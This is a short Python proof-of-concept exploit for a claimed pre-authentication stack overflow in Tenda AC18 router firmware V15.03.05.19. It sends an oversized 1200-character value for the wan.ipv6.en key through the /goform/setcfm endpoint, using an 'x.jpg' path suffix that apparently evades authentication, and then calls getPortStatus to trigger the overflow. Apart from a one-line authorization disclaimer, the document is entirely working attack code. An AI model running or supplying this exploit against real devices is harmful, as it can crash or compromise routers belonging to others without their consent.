#!/usr/bin/env python3
"""Tenda AC18 V15.03.05.19(6318) - pre-auth stack overflow via wan.ipv6.en.

Writes the CFM key through setcfm, then requests getPortStatus.  Only use against a
device you own or are authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
VALUE = "A" * 1200


def get(path):
    with urllib.request.urlopen(BASE + path, timeout=10) as r:
        print(path.split("?")[0], r.status, r.read(80))


if __name__ == "__main__":
    q = urllib.parse.urlencode({"name0": "wan.ipv6.en", "value0": VALUE, "save": "1"})
    get(f"/goform/setcfm/x.jpg?{q}")
    get("/goform/getPortStatus/x.jpg")
